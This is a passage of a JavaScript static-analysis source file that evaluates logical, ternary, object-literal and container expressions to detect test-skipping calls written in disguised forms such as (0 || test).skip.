      at: part.at + lead + offset
    });
    if (trimmed[0] === '(' && isWholeWrapped(trimmed)) {
      return truthiness(subPart(1, trimmed.length - 2),
        (depth || 0) + 1);
    }
    if (trimmed[0] === '!' && trimmed[1] !== '=') {
      const inner = truthiness(subPart(1), (depth || 0) + 1);
      return inner
        ? { truthy: !inner.truthy, nullish: false }
        : null;
    }
    if (/^typeof\b/.test(trimmed)) {
      const operand = subPart('typeof'.length);
      return isInertExpr(operand)
        ? { truthy: true, nullish: false } : null;
    }
    if (/^void\b/.test(trimmed)) {
      const operand = subPart('void'.length);
      return isInertExpr(operand)
        ? { truthy: false, nullish: true } : null;
    }
    const assign = /^[A-Za-z_$][\w$]*\s*=(?![=>])\s*/
      .exec(trimmed);
    if (assign) {
      // Only a literal assignment may be blanked with
      // the condition; x = assert would hide the
      // alias binding from the scans below.
      const rhs = subPart(assign[0].length);
      return literalScalar(rhs)
        ? truthiness(rhs, (depth || 0) + 1) : null;
    }
    const logical = splitOps(part.text, part.at);
    if (logical) {
      const selected = evaluateLogical(logical.parts,
        logical.ops, (depth || 0) + 1);
      return selected
        ? truthiness(selected, (depth || 0) + 1) : null;
    }
    if (!part.text.includes(';')) {
      const comma = splitParts(part.text, part.at);
      if (comma.length > 1 &&
          comma.slice(0, -1).every((p) => isInertExpr(p))) {
        return truthiness(comma[comma.length - 1],
          (depth || 0) + 1);
      }
    }
    return null;
  };
  // The operand a logical expression is guaranteed to
  // select, or null: same/dangerous branches as
  // before, and a literal/dangerous operand deciding
  // its operator ((0 || test), (1 && test),
  // (null ?? test), (test || foo) — test is truthy).
  // && binds tighter than ||, so (1 || 0 && test)
  // selects 1 and stays green; ?? never mixes with
  // ||/&& unparenthesized in valid code. A selected
  // falsy literal ((0 && test), (1 || test)) is
  // returned as itself: its .skip throws, it does
  // not disable, and unwrapping to it keeps it green.
  const evaluateLogical = (parts, ops, depth) => {
    if (sameBranch(parts)) return parts[0];
    const known = parts.map((p) => truthiness(p, depth));
    if (ops.includes('??')) {
      if (!ops.every((op) => op === '??')) return null;
      for (let i = 0; i < parts.length; i++) {
        if (!known[i]) return null;
        if (!known[i].nullish || i === parts.length - 1) {
          return parts[i];
        }
      }
      return null;
    }
    // Split into || terms of && operands.
    const terms = [[0]];
    ops.forEach((op, i) => {
      if (op === '||') terms.push([i + 1]);
      else terms[terms.length - 1].push(i + 1);
    });
    const termResult = (term) => {
      for (let j = 0; j < term.length; j++) {
        const idx = term[j];
        if (!known[idx]) return null;
        if (!known[idx].truthy || j === term.length - 1) {
          return { part: parts[idx],
            truthy: known[idx].truthy };
        }
      }
      return null;
    };
    for (let i = 0; i < terms.length; i++) {
      const result = termResult(terms[i]);
      if (!result) return null;
      if (result.truthy || i === terms.length - 1) {
        return result.part;
      }
    }
    return null;
  };
  const parenEdit = (at, matches) => {
    const close = matches.get(at);
    if (close === undefined || close - at > 1000) return null;
    if (/^\s*=>/.test(text.slice(close + 1, close + 8))) {
      return null; // arrow parameters
    }
    const prev = prevInfo(at);
    if (prev.word && !PREV_ALLOW.has(prev.word)) {
      // A call, or if/for/while/switch/catch/with
      // parentheses: not a grouping wrap.
      return null;
    }
    if (prev.char === '.' || prev.char === ']') {
      // o.m(…) / o['m'](…) / require?.(…): call
      // parentheses after a member, never grouping.
      return null;
    }
    if (prev.char === ')') {
      // foo()(0 || test).skip calls foo()'s result
      // with the wrapped value; only a control-flow
      // condition before it (if (x) (0 || test).skip)
      // makes this a grouping wrap of its own.
      let i = at - 1;
      while (i >= 0 && /\s/.test(text[i])) i--;
      const open = matches.get(i);
      const before = open === undefined
        ? { word: '' } : prevInfo(open);
      if (!['if', 'for', 'while', 'switch', 'catch',
          'with'].includes(before.word)) {
        return null;
      }
    }
    const inside = text.slice(at + 1, close);
    const edit = (part) => {
      const span = keepSpan(part);
      if (isKeepable(part)) {
        return { start: at, end: close + 1,
          keepStart: span.start, keepEnd: span.end };
      }
      // Keep the grouping parens around a value that
      // cannot stand bare ((0 && test) stays exactly
      // that); a no-op edit is no edit at all.
      const keepRanges = [[at, at + 1],
        [span.start, span.end], [close, close + 1]];
      const kept = new Set();
      for (const [a, b] of keepRanges) {
        for (let i = a; i < b; i++) kept.add(i);
      }
      let changes = false;
      for (let i = at; i <= close; i++) {
        if (!kept.has(i) && !/\s/.test(text[i])) {
          changes = true;
          break;
        }
      }
      if (!changes) return null;
      return { start: at, end: close + 1,
        keepStart: span.start, keepEnd: span.end,
        keepRanges };
    };
    if (isAtom(inside) ||
        literalScalar({ text: inside, at: at + 1 })) {
      return edit({ text: inside, at: at + 1 });
    }
    const trimmed = inside.trim();
    if ((trimmed[0] === '[' || trimmed[0] === '{') &&
        isWholeWrapped(trimmed) &&
        /^\s*(?:\?\.\s*|\.\s*|\[)/.test(
          text.slice(close + 1, close + 16))) {
      // ([test])[0] / ({0:test})[0] / ({a:test}).a:
      // blank the parens; the array/object selection
      // unwraps on the next pass.
      return { start: at, end: close + 1,
        keepStart: at + 1, keepEnd: close };
    }
    if (/^(?:(?:globalThis|global)\s*(?:\?\.\s*|\.\s*))?Object(?![\w$])/.test(trimmed) ||
        /^new\s+(?:(?:globalThis|global)\s*(?:\?\.\s*|\.\s*))?(?:Map|Set|WeakRef)(?![\w$])/.test(trimmed)) {
      if (/^\s*(?:\?\.\s*|\.\s*|\[)/.test(
          text.slice(close + 1, close + 16))) {
        // (Object.assign([],[test]))[0] /
        // (new Map([[0,test]])).get(0) /
        // (new Set([test])).values()… /
        // (new WeakRef(test)).deref(): blank the
        // parens; the container/identity selection
        // unwraps on the next pass (round-26/27).
        return { start: at, end: close + 1,
          keepStart: at + 1, keepEnd: close };
      }
    }
    if (!inside.includes(';')) {
      const comma = splitParts(inside, at + 1);
      if (comma.length > 1 &&
          comma.slice(0, -1).every((p) => isInertExpr(p))) {
        return edit(comma[comma.length - 1]);
      }
    }
    const logical = splitOps(inside, at + 1);
    if (logical) {
      const selected = evaluateLogical(logical.parts,
        logical.ops, 0);
      if (selected) return edit(selected);
    }
    // Ternary: (true ? test : test), (cond ? test :
    // it) — branches the same atom/root unwrap to
    // the first; a condition of known truthiness
    // (2, 'x', !0, null, test itself) selects its
    // branch exactly, and the other branch, which
    // never runs, is blanked with the condition.
    let depth = 0;
    let qAt = -1;
    for (let i = 0; i < inside.length; i++) {
      const c = inside[i];
      if (c === '(' || c === '[' || c === '{') depth++;
      else if (c === ')' || c === ']' || c === '}') depth--;
      else if (depth === 0 && c === '?' &&
          inside[i + 1] !== '.' && inside[i + 1] !== '?' &&
          inside[i - 1] !== '?') {
        qAt = i;
        break;
      }
    }
    if (qAt !== -1) {
      let nested = 0;
      depth = 0;
      for (let i = qAt + 1; i < inside.length; i++) {
        const c = inside[i];
        if (c === '(' || c === '[' || c === '{') depth++;
        else if (c === ')' || c === ']' || c === '}') depth--;
        else if (depth === 0 && c === '?' &&
            inside[i + 1] !== '.' &&
            inside[i + 1] !== '?' &&
            inside[i - 1] !== '?') nested++;
        else if (depth === 0 && c === ':') {
          if (nested > 0) {
            nested--;
            continue;
          }
          const cond = { text: inside.slice(0, qAt),
            at: at + 1 };
          const branches = [
            { text: inside.slice(qAt + 1, i),
              at: at + 1 + qAt + 1 },
            { text: inside.slice(i + 1),
              at: at + 1 + i + 1 }
          ];
          const known = truthiness(cond, 0);
          if (known) {
            return edit(branches[known.truthy ? 0 : 1]);
          }
          if (sameBranch(branches)) {
            return edit(branches[0]);
          }
          break;
        }
      }
    }
    return null;
  };
  // Extraction out of an object literal:
  // ({0:test})[0], ({a:test}).a, ({a:test})['a'],
  // a shorthand/spread/getter value likewise. The
  // selected entry is the last definite entry for
  // the key; a later unknown spread/computed key
  // could override it and refuses the unwrap, and
  // every other entry is evaluated and blanked, so
  // it must be inert. A block, a destructuring
  // pattern, and a member bracket are not object
  // literals and are left alone.
  const objectEdit = (at, matches) => {
    const close = matches.get(at);
    if (close === undefined || close - at > 2000) {
      return null;
    }
    const prev = prevInfo(at);
    const spreadPrev = text.slice(at - 3, at) === '...';
    // A block/destructuring pattern has no member
    // selection after its close in valid code, so a
    // selection there (the parens of ({a:test}).a
    // already blanked by parenEdit, leaving the
    // object in statement position) is read as the
    // object extraction it was spelled as.
    if (!spreadPrev &&
        !(prev.word && PREV_ALLOW.has(prev.word)) &&
        !'=(:,[!&|?+-*%<>^~;{})'.includes(prev.char) &&
        prev.char !== '') {
      return null;
    }
    const rest = text.slice(close + 1, close + 96);
    let key = null;
    let selEnd = null;
    const member = /^\s*(?:\?\.\s*|\.\s*)([A-Za-z_$][\w$]*)/
      .exec(rest);
    if (member) {
      key = member[1];
      selEnd = close + 1 + member[0].length;
    } else {
      const bracketHead = /^\s*(?:\?\.)?\s*\[/.exec(rest);
      if (!bracketHead) return null;
      const openBracket = close + bracketHead[0].length;
      const closeBracket = matches.get(openBracket);
      if (closeBracket === undefined ||
          closeBracket - close > 128) {
        return null;
      }
      const scalar = literalScalar({
        text: text.slice(openBracket + 1, closeBracket),
        at: openBracket + 1
      });
      if (!scalar) return null;
      key = scalar.kind === 'bigint'
        ? String(BigInt(scalar.value))
        : String(scalar.value);
      selEnd = closeBracket + 1;
    }
    // Entries in evaluation order: {key, value} for a
    // definite entry (value null when the entry's
    // value is not read here — a method/setter),
    // {unknown:true} for a spread/computed entry that
    // could carry any key, {entry} for the inert
    // check of a non-selected entry.
    const collectEntries = (inside, base, depth) => {
      if (depth > 4) return null;
      const entries = [];
      for (const entry of splitParts(inside, base)) {
        const entryText = entry.text.trim();
        if (entryText === '') continue;
        const lead = entry.text.length -
          entry.text.trimStart().length;
        const entryAt = entry.at + lead;
        if (entryText.startsWith('...')) {
          const value = {
            text: entry.text.slice(lead + 3),
            at: entryAt + 3
          };
          const valueText = value.text.trim();
          if (valueText[0] === '{' &&
              isWholeWrapped(valueText)) {
            const valueLead = value.text.length -
              value.text.trimStart().length;
            const inner = collectEntries(
              value.text.slice(valueLead + 1,
                valueLead + valueText.length - 1),
              value.at + valueLead + 1, depth + 1);
            if (!inner) return null;
            // Spread copies own enumerable entries:
            // a source __proto__ literal sets its
            // prototype and is never copied, while
            // an own method keeps that prototype as
            // its super home.
            if (!withProtoEntries(inner)) return null;
            entries.push(...inner
              .filter((item) => !item.protoCandidate)
              .map((item) =>
                ({ ...item, spreadEntry: true })));
          } else if (literalObjectEntries(value, depth)) {
            // Round-27 متوسط: ({...[test]})[0] and
            // its string/fromEntries kin — spreading
            // an array literal into an object carries
            // its indices as keys, exactly like the
            // object-literal spread above (while
            // Object.assign({}, [test])[0] already
            // unwrapped).
            entries.push(
              ...literalObjectEntries(value, depth));
          } else {
            entries.push({ unknown: true, entry,
              inert: isInertExpr(entry) });
          }
          continue;
        }
        const getter = /^get\s+(?:([A-Za-z_$][\w$]*)|\[\s*(?:\$\{(?:[^{}]|\{[^{}]*\})*\}\s*)?\])\s*\(\s*\)\s*\{\s*return\s+/
          .exec(entryText);
        if (getter) {
          let getterKey = getter[1];
          if (getterKey === undefined && sourceText) {
            getterKey = literalBodies(sourceText.slice(
              entryAt, entryAt + getter[0].length))[0];
          }
          const valueAt = entryAt + getter[0].length;
          const valueText = text.slice(valueAt,
            entry.at + entry.text.trimEnd().length - 1)
            .replace(/;\s*$/, '');
          entries.push({ key: getterKey,
            value: getterKey === undefined
              ? null
              : { text: valueText, at: valueAt },
            entry, getter: true,
            inert: getterKey !== undefined &&
              isInertExpr({ text: valueText,
                at: valueAt }),
            keyInert: true });
          continue;
        }
        // Top-level colon separating key and value.
        let colon = -1;
        let entryDepth = 0;
        for (let i = 0; i < entry.text.length; i++) {
          const c = entry.text[i];
          if (c === '(' || c === '[' || c === '{') {
            entryDepth++;
          } else if (c === ')' || c === ']' || c === '}') {
            entryDepth--;
          } else if (c === ':' && entryDepth === 0) {
            colon = i;
            break;
          }
        }
        if (colon === -1) {
          if (/^[A-Za-z_$][\w$]*$/.test(entryText)) {
            entries.push({ key: entryText,
              value: { text: entryText, at: entryAt },
              entry, inert: isInertExpr(entry),
              keyInert: true });
          } else {
            // Round-28 متوسط: a method-shorthand
            // entry — its identity value is read by
            // parseMethodShorthand; a non-identity
            // method/setter/async keeps its key known
            // and its value unread, as before.
            const method = parseMethodShorthand(
              entryText, entryAt, entry.at);
            if (method && method.kind === 'get' &&
                method.parsed) {
              entries.push({ key: method.key,
                value: method.key === undefined
                  ? null : method.parsed.value,
                entry, getter: true,
                inert: method.inert,
                unknown: method.key === undefined,
                keyInert: true });
            } else if (method) {
              entries.push({ key: method.key,
                value: null,
                methodIdentity: method.parsed,
                paramIdentity: method.paramIdentity,
                entry, inert: method.inert,
                unknown: method.key === undefined,
                keyInert: true });
            } else {
              const name = /^(?:async\s+)?\*?\s*(?:get\s+|set\s+)?([A-Za-z_$][\w$]*)/
                .exec(entryText);
              entries.push({
                key: name ? name[1] : undefined,
                value: null, entry, inert: false,
                unknown: !name });
            }
          }
          continue;
        }
        const keyPart = {
          text: entry.text.slice(0, colon),
          at: entry.at
        };
        const keyText = keyPart.text.trim();
        let entryKey;
        if (/^[A-Za-z_$][\w$]*$/.test(keyText)) {
          entryKey = keyText;
        } else if (keyText[0] === '[' &&
            isWholeWrapped(keyText)) {
          const keyLead = keyPart.text.length -
            keyPart.text.trimStart().length;
          const scalar = literalScalar({
            text: keyPart.text.slice(keyLead + 1,
              keyLead + keyText.length - 1),
            at: keyPart.at + keyLead + 1
          });
          entryKey = scalar
            ? (scalar.kind === 'bigint'
                ? String(BigInt(scalar.value))
                : String(scalar.value))
            : undefined;
        } else {
          const scalar = literalScalar(keyPart);
          entryKey = scalar
            ? (scalar.kind === 'bigint'
                ? String(BigInt(scalar.value))
                : String(scalar.value))
            : undefined;
        }
        const value = {
          text: entry.text.slice(colon + 1),
          at: entry.at + colon + 1
        };
        const keyInert = entryKey !== undefined &&
          (keyText[0] !== '[' || isInertExpr({
            text: keyPart.text.slice(
              keyPart.text.indexOf('[') + 1,
              keyPart.text.lastIndexOf(']')),
            at: keyPart.at + keyPart.text.indexOf('[') + 1
          }));
        const identity = entryKey === undefined
          ? null : functionValueIdentity(value);
        entries.push({ key: entryKey,
          value: entryKey === undefined ? null : value,
          methodIdentity: identity,
          entry, unknown: entryKey === undefined,
          protoCandidate: entryKey === '__proto__' &&
            keyText[0] !== '[',
          keyInert,
          inert: keyInert && (identity
            ? identity.inert : isInertExpr(value)) });
      }
      return entries;
    };
    let entries = collectEntries(
      text.slice(at + 1, close), at + 1, 0);
    if (!entries) return null;
    // Round-30 متوسط: ({__proto__: {m(){return
    // test;}}}).m() selects the prototype literal's
    // entry under the own entries.
    entries = withProtoEntries(entries);
    if (!entries) return null;
    let selected = null;
    let maybeOverridden = false;
    for (const item of entries) {
      if (item.unknown) {
        if (selected) maybeOverridden = true;
        continue;
      }
      if (item.key === key) {
        selected = item;
        maybeOverridden = false;
      }
    }
    if (!selected && !maybeOverridden) {
      // ({__proto__: test}).skip: the read lands on
      // the prototype value itself.
      const proto = entries.find((item) =>
        item.protoValue);
      if (proto &&
          entries.every((item) => item === proto ||
            (item.inert && !item.unknown))) {
        const span = keepSpan(proto.protoValue);
        return editKeeping(at, close + 1,
          { ...span, part: proto.protoValue,
            wrap: !isKeepable(proto.protoValue) });
      }
    }
    if (!selected || maybeOverridden ||
        selected.keyInert === false ||
        (!selected.value && !selected.methodIdentity &&
         !selected.paramIdentity)) {
      return null;
    }
    for (const item of entries) {
      if (item === selected) continue;
      // A spread of an object literal was flattened
      // into its entries above; every other entry
      // is evaluated and blanked, so it must be
      // inert. The selected getter's own entry is
      // the selected item and is kept by its value.
      if (!item.inert) return null;
    }
    if (selected.methodIdentity) {
      // ({m(){return test;}}).m().skip: the call
      // of the literal identity method is the value
      // it returns; an uncalled method is a function
      // and refuses, staying green.
      const identityEdit = identityCallEdit(at, selEnd,
        selected.methodIdentity, matches,
        awaitedBefore(at),
        (parsed, awaited) => resolveObjectThisSpan(
          parsed.value, entries, awaited, 0, matches,
          selected.superEntries));
      if (identityEdit || !selected.value) {
        return identityEdit;
      }
      // A function-valued entry uncalled (or its
      // async call unawaited) is the function itself:
      // fall through to keeping that value, exactly
      // as before it carried an identity reading.
    }
    const selectedParam = selected.paramIdentity ||
      (selected.value &&
        identityParam(selected.value));
    if (selectedParam) {
      // ({m(x) { return x; }}).m.apply(null,
      // [test]) and its function-value/getter kin:
      // the call selects its literal argument.
      const paramEdit = identityParamCallEdit(at,
        selEnd, selectedParam, matches,
        awaitedBefore(at));
      if (paramEdit || !selected.value) {
        return paramEdit;
      }
    }
    if (selected.getter && selected.value) {
      const awaited = awaitedBefore(at);
      const inner = resolveObjectThisSpan(
        selected.value, entries, awaited, 0, matches,
        selected.superEntries);
      if (inner) {
        if (inner.asyncPending && !awaited) {
          return null;
        }
        const span = expandAwaitParens(at, {
          end: selEnd, async: inner.asyncPending,
          awaited });
        return editKeeping(span.start, span.end,
          inner.span);
      }
    }
    const span = keepSpan(selected.value);
    const edit = { start: at, end: selEnd,
      keepStart: span.start, keepEnd: span.end };
    if (!isKeepable(selected.value)) {
      edit.replacements = [
        { at, char: '(' }, { at: selEnd - 1, char: ')' }
      ];
    }
    return edit;
  };
  const arrayOfEdit = (at, matches) => {
    const ofForm = text.startsWith('Array.of(', at);
    const fromForm = text.startsWith('Array.from(', at);
    if (!ofForm && !fromForm) return null;
    const prev = prevInfo(at);
    if ((prev.word && !PREV_ALLOW.has(prev.word)) ||
        prev.char === '.') {
      return null;
    }
    const openParen = at + (ofForm ? 8 : 10);
    const closeParen = matches.get(openParen);
    if (closeParen === undefined ||
        closeParen - at > 1000) {
      return null;
    }
    const ext = extractionAfter(closeParen + 1, matches);
    if (!ext) return null;
    const args = splitParts(
      text.slice(openParen + 1, closeParen),
      openParen + 1);
    let parts;
    if (ofForm) {
      parts = expandParts(args, 0) || args;
    } else {
      // A mapping callback (Array.from('x', () =>
      // test)) is callback extraction, inside the
      // documented dataflow bound: only the
      // one-argument form unwraps.
      if (args.length !== 1) return null;
      const iterable = literalIterableParts(args[0], 0);
      if (iterable) {
        if (!iterable.extras.every((extra) =>
            isInertExpr(extra))) {
          return null;
        }
        parts = iterable.parts;
      } else {
        // An array-like object literal:
        // Array.from({length: 1, 0: test})[0].
        const container = literalContainer(args[0]);
        const read = container &&
          container.kind === 'object' &&
          containerEntries(container, 0);
        if (!read) return null;
        const byKey = new Map(read.entries
          .map((entry) => [entry.key, entry]));
        const lengthEntry = byKey.get('length');
        const lengthScalar = lengthEntry &&
          lengthEntry.value
          ? literalScalar(lengthEntry.value) : null;
        if (!lengthScalar ||
            lengthScalar.kind !== 'number' ||
            !(lengthScalar.value >= 0) ||
            lengthScalar.value > 1000) {
          return null;
        }
        parts = [];
        for (let i = 0;
            i < Math.trunc(lengthScalar.value); i++) {
          const entry = byKey.get(String(i));
          parts.push(entry && entry.value
            ? entry.value
            : { text: '0', at: args[0].at,
                replacementChar: '0' });
        }
        for (const entry of read.entries) {
          if (entry.key !== 'length' &&
              !/^(0|[1-9]\d*)$/.test(entry.key) &&
              !entry.inert) {
            return null;
          }
        }
      }
    }
    const picked = ext.pick(parts);
    const { span, end } = chainPairSpan(picked,
      ext.end, matches);
    if (!span || !elementsInert(parts, span, 0)) {
      return null;
    }
    const edit = { start: at, end,
      keepStart: span.start, keepEnd: span.end };
    if (span.replacements) {
      edit.replacements = span.replacements;
    } else if (span.wrap) {
      edit.replacements = [
        { at, char: '(' }, { at: end - 1, char: ')' }
      ];
    }
    return edit;
  };
  // Round-26 متوسط: extraction out of a literal
  // container built in place — Object.fromEntries
  // ([[0,test]])[0], Object.assign([],[test])[0] and
  // its object-target kin (assign({},[test])[0],
  // assign([test],[])[0], assign({},{0:test})[0]),
  // new Map([[0,test]]).get(0) — the container
  // sisters of the array/object-literal extraction
  // above. The merge/selection is read with its real
  // semantics: entries apply in order and a later
  // entry overrides an earlier one (assign([test],
  // [foo])[0] unwraps to foo and stays green), a
  // selection landing on a hole/absent key throws
  // and is left alone, and every non-selected entry
  // is evaluated and blanked by the unwrap, so it
  // must be inert — a disabling call in one is never
  // blanked away. A shadowed Object/Map name (a
  // declaration anywhere in the file) is dataflow
  // again and refuses; globalThis.Object/Map read
  // exactly. Object.values/Object.entries stay
  // inside the documented dataflow bound.
  const memberNameAfter = (pos, matches) => {
    const rest = text.slice(pos, pos + 96);
    const dot = /^\s*(?:\?\.\s*|\.\s*)([A-Za-z_$][\w$]*)/
      .exec(rest);
    if (dot) return { name: dot[1],
      start: pos + dot[0].indexOf(
        dot[0].includes('?.') ? '?.' : '.'),
      end: pos + dot[0].length };
    const bracket = /^\s*(?:\?\.)?\s*\[/.exec(rest);
    if (!bracket) return null;
    const open = pos + bracket[0].length - 1;
    const close = matches.get(open);
    if (close === undefined || close - pos > 128) {
      return null;
    }
    const scalar = literalScalar({
      text: text.slice(open + 1, close), at: open + 1
    });
    if (!scalar) return null;
    return { name: scalar.kind === 'bigint'
        ? String(BigInt(scalar.value))
        : String(scalar.value),
      start: pos + bracket[0].search(/\?|\[/),
      end: close + 1 };
  };
  const callArgsAfter = (pos, matches) => {
    const head = /^\s*(?:\?\.\s*)?\(/
      .exec(text.slice(pos, pos + 16));
    if (!head) return null;
    const open = pos + head[0].length - 1;
    const close = matches.get(open);
    if (close === undefined) return null;
    const inside = text.slice(open + 1, close);
    const insideSource = sourceText
      ? sourceText.slice(open + 1, close) : null;
    let args = (inside.trim() === '' &&
        (insideSource === null ||
         insideSource.trim() === ''))
      ? [] : splitParts(inside, open + 1);
    if (args.length > 1 &&
        args[args.length - 1].text.trim() === '' &&
        (partSource(args[args.length - 1]) === null ||
         partSource(args[args.length - 1]).trim() === '')) {
      args = args.slice(0, -1); // trailing comma
    }
    return { open, close, args, end: close + 1 };
  };
  const expandParts = (parts, depth) => {
    if ((depth || 0) > 8) return null;
    const out = [];
    for (const part of parts) {
      const trimmed = part.text.trim();
      if (/^\.\.\./.test(trimmed)) {
        const lead = part.text.length -
          part.text.trimStart().length;
        const rest = {
          text: part.text.slice(lead + 3),
          at: part.at + lead + 3
        };
        const container = literalContainer(rest);
        if (container && container.kind === 'array') {
          const inner = expandParts(container.parts,
            (depth || 0) + 1);
          if (!inner) return null;
          out.push(...inner);
          continue;
        }
        // Round-27 متوسط: a spread of a literal
        // iterator (...new Set([test]),
        // ...[test].values(), ...new Map(…)
        // .values()) expands to the elements it
        // yields, read by literalIterableParts below.
        const iterable = literalIterableParts(rest,
          (depth || 0) + 1);
        if (!iterable) return null;
        // The extras are evaluated-and-blanked
        // operands (a duplicate Set element, an extra
        // constructor argument): the unwrap blanks
        // them, so each must be inert, exactly like a
        // non-selected element.
        if (!iterable.extras.every((extra) =>
            isInertExpr(extra))) {
          return null;
        }
        out.push(...iterable.parts);
      } else {
        out.push(part);
      }
    }
    return out;
  };
  const collectObjectEntries = (inside, base, depth) => {
    if (depth > 4) return null;
    const entries = [];
    for (const entry of splitParts(inside, base)) {
      const entryText = entry.text.trim();
      if (entryText === '') continue;
      const lead = entry.text.length -
        entry.text.trimStart().length;
      const entryAt = entry.at + lead;
      if (entryText.startsWith('...')) {
        const value = {
          text: entry.text.slice(lead + 3),
          at: entryAt + 3
        };
        const container = literalContainer(value);
        const spread = container &&
          containerEntries(container, depth + 1);
        if (spread) {
          if (!withProtoEntries(spread.entries)) {
            return null;
          }
          entries.push(...spread.entries
            .filter((item) => !item.protoCandidate)
            .map((item) => ({ ...item,
              spreadEntry: true })));
          continue;
        }
        // Round-27 متوسط: {...[test]} / {...'ab'} /
        // {...Object.fromEntries([[0,test]])} spread
        // the same definite entries.
        const objectEntries =
          literalObjectEntries(value, depth + 1);
        if (!objectEntries) return null;
        entries.push(...objectEntries);
        continue;
      }
      const getter = /^get\s+(?:([A-Za-z_$][\w$]*)|\[\s*(?:\$\{(?:[^{}]|\{[^{}]*\})*\}\s*)?\])\s*\(\s*\)\s*\{\s*return\s+/
        .exec(entryText);
      if (getter) {
        let getterKey = getter[1];
        if (getterKey === undefined && sourceText) {
          getterKey = literalBodies(sourceText.slice(
            entryAt, entryAt + getter[0].length))[0];
        }
        const valueAt = entryAt + getter[0].length;
        const valueText = text.slice(valueAt,
          entry.at + entry.text.trimEnd().length - 1)
          .replace(/;\s*$/, '');
        entries.push({ key: getterKey,
          value: getterKey === undefined
            ? null : { text: valueText, at: valueAt },
          unknown: getterKey === undefined,
          getter: true,
          inert: getterKey !== undefined &&
            isInertExpr({ text: valueText,
              at: valueAt }),
          keyInert: true });
        continue;
      }
      let colon = -1;
      let entryDepth = 0;
      for (let i = 0; i < entry.text.length; i++) {
        const c = entry.text[i];
        if (c === '(' || c === '[' || c === '{') {
          entryDepth++;
        } else if (c === ')' || c === ']' || c === '}') {
          entryDepth--;
        } else if (c === ':' && entryDepth === 0) {
          colon = i;
          break;
        }
      }
      if (colon === -1) {
        if (/^[A-Za-z_$][\w$]*$/.test(entryText)) {
          entries.push({ key: entryText,
            value: { text: entryText, at: entryAt },
            inert: isInertExpr(entry), keyInert: true });
        } else {
          // Round-28 متوسط: method shorthand in a
          // literal container, read the same way as
          // in objectEdit above.
          const method = parseMethodShorthand(
            entryText, entryAt, entry.at);
          if (method && method.kind === 'get' &&
              method.parsed) {
            entries.push({ key: method.key,
              value: method.key === undefined
                ? null : method.parsed.value,
              getter: true, inert: method.inert,
              unknown: method.key === undefined,
              keyInert: true });
          } else if (method) {
            entries.push({ key: method.key,
              value: null,
              methodIdentity: method.parsed,
              paramIdentity: method.paramIdentity,
              inert: method.inert,
              unknown: method.key === undefined,
              keyInert: true });
          } else {
            const name = /^(?:async\s+)?\*?\s*(?:get\s+|set\s+)?([A-Za-z_$][\w$]*)/
              .exec(entryText);
            entries.push({
              key: name ? name[1] : undefined,
              value: null, inert: false,
              unknown: !name, keyInert: true });
          }
        }
        continue;
      }
      const keyPart = {
        text: entry.text.slice(0, colon), at: entry.at
      };
      const keyText = keyPart.text.trim();
      let entryKey;
      if (/^[A-Za-z_$][\w$]*$/.test(keyText)) {
        entryKey = keyText;
      } else if (keyText[0] === '[' &&
          isWholeWrapped(keyText)) {
        const keyLead = keyPart.text.length -
          keyPart.text.trimStart().length;
        const scalar = literalScalar({
          text: keyPart.text.slice(keyLead + 1,
            keyLead + keyText.length - 1),
          at: keyPart.at + keyLead + 1
        });
        entryKey = scalar
          ? (scalar.kind === 'bigint'
              ? String(BigInt(scalar.value))
              : String(scalar.value))
          : undefined;
      } else {
        const scalar = literalScalar(keyPart);
        entryKey = scalar
          ? (scalar.kind === 'bigint'
              ? String(BigInt(scalar.value))
              : String(scalar.value))
          : undefined;
      }
      const value = {
        text: entry.text.slice(colon + 1),
        at: entry.at + colon + 1
      };
      const keyInert = entryKey !== undefined &&
        (keyText[0] !== '[' || isInertExpr({
          text: keyPart.text.slice(
            keyPart.text.indexOf('[') + 1,
            keyPart.text.lastIndexOf(']')),
          at: keyPart.at + keyPart.text.indexOf('[') + 1
        }));
      const identity = entryKey === undefined
        ? null : functionValueIdentity(value);
      entries.push({ key: entryKey,
        value: entryKey === undefined ? null : value,
        methodIdentity: identity,
        unknown: entryKey === undefined, keyInert,
        protoCandidate: entryKey === '__proto__' &&
          keyText[0] !== '[',
        inert: keyInert && (identity
          ? identity.inert : isInertExpr(value)) });
    }
    return entries;
  };
  const literalContainer = (part) => {
    const trimmed = part.text.trim();
    if ((trimmed[0] !== '[' && trimmed[0] !== '{') ||
        !isWholeWrapped(trimmed)) {
      return null;
    }
    const lead = part.text.length -
      part.text.trimStart().length;
    const inside = part.text.slice(lead + 1,
      lead + trimmed.length - 1);
    const base = part.at + lead + 1;
    if (trimmed[0] === '[') {
      return { kind: 'array',
        parts: elementList(inside, base) };
    }
    const entries = collectObjectEntries(inside, base, 0);
    return entries ? { kind: 'object', entries } : null;
  };
  // The definite entries of a literal container, in
  // evaluation order, or null when an entry could
  // carry an unknown key (a spread/computed entry
  // that is no literal container/scalar).
  const containerEntries = (container, depth) => {
    if ((depth || 0) > 8) return null;
    if (container.kind === 'object') {
      if (container.entries.some((e) => e.unknown)) {
        return null;
      }
      return { entries: container.entries,
        arrayLength: null };
    }
    const parts = expandParts(container.parts, depth);
    if (!parts) return null;
    const entries = [];
    parts.forEach((part, i) => {
      if (isHole(part)) return;
      entries.push({ key: String(i), value: part,
        inert: isInertExpr(part), keyInert: true });
    });
    return { entries, arrayLength: parts.length };
  };
  // Round-31 متوسط: the known truthiness/nullishness
  // of the member/entry a logical assignment reads
  // (C.m ??= …, this.m ||= …, C.prototype.m &&= …),
  // or null when it is not known here. A method/
  // identity function is truthy, a getter reads as
  // its return, a plain value as its literal
  // truthiness; a setter-only or unknown entry is
  // unknown, so the conditional assignment over it
  // refuses instead of guessing which value runs.
  const candidateTruthiness = (shape) => {
    if (!shape || shape.unknown || shape.protoValue ||
        shape.setter) {
      return null;
    }
    if (shape.getter) {
      if (shape.methodIdentity) {
        return { truthy: true, nullish: false };
      }
      return shape.value
        ? truthiness(shape.value) : null;
    }
    if (shape.getterReturnPart) {
      return functionValueIdentity(
          shape.getterReturnPart)
        ? { truthy: true, nullish: false }
        : truthiness(shape.getterReturnPart);
    }
    if (shape.parsed || shape.methodIdentity ||
        shape.functionValue ||
        ['method', 'generator', 'async']
          .includes(shape.memberKind)) {
      return { truthy: true, nullish: false };
    }
    const part = shape.valuePart || shape.value;
    if (!part) return null;
    if (functionValueIdentity(part)) {
      return { truthy: true, nullish: false };
    }
    return truthiness(part);
  };
  // Whether a logical assignment over the current
  // candidate (null = no such member, read as
  // undefined) definitely applies, definitely does
  // not, or is unknown here.
  const logicalDecision = (op, current, key) => {
    const known = current
      ? candidateTruthiness(current)
      : ['constructor', 'toString', 'valueOf',
